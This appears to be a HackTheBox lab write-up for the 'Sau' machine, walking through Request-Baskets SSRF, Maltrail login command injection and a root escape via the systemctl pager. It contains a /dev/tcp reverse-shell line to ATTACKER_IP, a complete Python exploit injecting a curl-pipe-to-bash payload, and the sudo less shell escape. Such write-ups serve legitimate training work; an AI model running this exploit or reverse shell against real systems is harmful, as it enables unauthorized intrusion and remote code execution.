---
title: 'Sau HackTheBox Writeup: Request-Baskets SSRF and systemctl Escape'
description: >-
  Sau HackTheBox writeup covering Request-Baskets SSRF, Maltrail command
  injection and Linux privilege escalation through a systemctl pager.
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# Sau HackTheBox Writeup: Request-Baskets SSRF and systemctl Escape

{% embed url="https://app.hackthebox.com/machines/sau" %}

{% hint style="warning" %}
**Skills:**

* Request-Baskets SSRF
* Maltrail command injection
* `systemctl` pager escape
{% endhint %}

## Reconnaissance

Create a workspace for scan output, content, and exploits.

```bash
mkdir {nmap,content,script,exploit}
```

<figure><img src="../../.gitbook/assets/image (1754).png" alt=""><figcaption></figcaption></figure>

Start with a full TCP scan. Port `22` and port `55555` are open.

```bash
nmap -p- --open -sS -n -PN --min-rate 5000 -vvv 10.129.229.26 -oG allPorts
```

<figure><img src="../../.gitbook/assets/image (2) (1) (1) (1) (1) (1) (1) (1) (1) (1).png" alt=""><figcaption></figcaption></figure>

Identify the exposed service versions.

```bash
nmap -sCV -p22,55555 10.129.229.26 -oN targeted
```

<figure><img src="../../.gitbook/assets/image (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1).png" alt=""><figcaption></figcaption></figure>

The HTTP service is Request-Baskets `1.2.1`.

<figure><img src="../../.gitbook/assets/image (2) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1).png" alt=""><figcaption></figcaption></figure>

This version is vulnerable to SSRF through basket forwarding.

<figure><img src="../../.gitbook/assets/image (3) (1) (1) (1) (1) (1) (1) (1) (1) (1).png" alt=""><figcaption></figcaption></figure>

The vulnerability lets us create a basket that forwards requests to an internal service.

{% embed url="https://github.com/lukehebe/CVE-2023-27163-POC" %}

## Initial access

Request-Baskets can reach the local Maltrail service. Maltrail's login endpoint accepts command injection.

### Prepare the listener

Create a reverse-shell script. Replace `ATTACKER_IP` with your VPN address.

```bash
echo 'bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1' > shell.sh
python3 -m http.server 80
nc -nvlp 4444
```

### Exploit the SSRF

Use the linked proof of concept to create a basket. It forwards requests to `127.0.0.1`.

Save the following script as `exploit.py`. It creates the basket and triggers the Maltrail payload.

{% code title="exploit.py" overflow="wrap" %}
```python
import argparse
import json
import sys

import requests


def get_args():
    parser = argparse.ArgumentParser(
        description="Exploit CVE-2023-27163 in Request-Baskets."
    )
    parser.add_argument("-t", "--target", required=True)
    parser.add_argument("-p", "--port", type=int, default=80)
    parser.add_argument("-b", "--basket", required=True)
    parser.add_argument("--local-ip", required=True)
    parser.add_argument("--local-port", type=int, default=80)
    parser.add_argument("--payload-file", required=True)
    return parser.parse_args()


def create_basket(target_url, basket_name):
    payload = {
        "forward_url": "http://127.0.0.1",
        "proxy_response": True,
        "insecure_tls": False,
        "expand_path": True,
        "capacity": 250,
    }

    response = requests.post(
        f"{target_url}/api/baskets/{basket_name}",
        json=payload,
    )

    if response.status_code in [200, 201, 202]:
        return response.json()["token"]

    print(f"Failed to create the basket: {response.text}")
    sys.exit(1)


def trigger_rce(target_url, basket_name, token, local_ip, local_port, payload_file):
    payload_url = f"http://{local_ip}:{local_port}/{payload_file}"
    headers = {
        "Authorization": f"Bearer {token}",
        "Content-Type": "application/x-www-form-urlencoded",
    }
    data = f"username=;`curl {payload_url} | bash`"

    response = requests.post(
        f"{target_url}/{basket_name}/login",
        data=data,
        headers=headers,
    )

    if response.status_code in [200, 201, 202]:
        print("Payload sent. Check the listener.")
        return

    print(f"RCE trigger failed: {response.text}")


def main():
    args = get_args()
    target_url = f"http://{args.target}:{args.port}"
    token = create_basket(target_url, args.basket)
    trigger_rce(
        target_url,
        args.basket,
        token,
        args.local_ip,
        args.local_port,
        args.payload_file,
    )


if __name__ == "__main__":
    main()
```
{% endcode %}

{% code overflow="wrap" %}
```bash
python3 exploit.py -t 10.129.229.26 -p 55555 -b shell --local-ip 10.10.15.2 --local-port 80 --payload-file shell.sh
```
{% endcode %}

The exploit requests the Maltrail login endpoint through the basket. It downloads `shell.sh` and returns a shell.

<figure><img src="../../.gitbook/assets/image (4) (1) (1) (1) (1) (1) (1) (1) (1) (1).png" alt=""><figcaption></figcaption></figure>

### User flag

<figure><img src="../../.gitbook/assets/image (5) (1) (1) (1) (1) (1) (1) (1).png" alt=""><figcaption></figcaption></figure>

## Privilege escalation

Check the current user's sudo permissions.

{% code overflow="wrap" %}
```bash
sudo -l
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (1778).png" alt=""><figcaption></figcaption></figure>

The user can view the `trail.service` status as root. `systemctl` opens the output in `less`.

<figure><img src="../../.gitbook/assets/image (1784).png" alt=""><figcaption></figcaption></figure>

Run the permitted command. Ensure the output opens in the pager.

```bash
sudo /usr/bin/systemctl status trail.service
```

Inside `less`, run a shell escape.

{% code overflow="wrap" %}
```bash
!sh
```
{% endcode %}

The resulting shell runs as `root`.

<figure><img src="../../.gitbook/assets/image (1785).png" alt=""><figcaption></figcaption></figure>

### Root flag

<figure><img src="../../.gitbook/assets/image (1786).png" alt=""><figcaption></figcaption></figure>
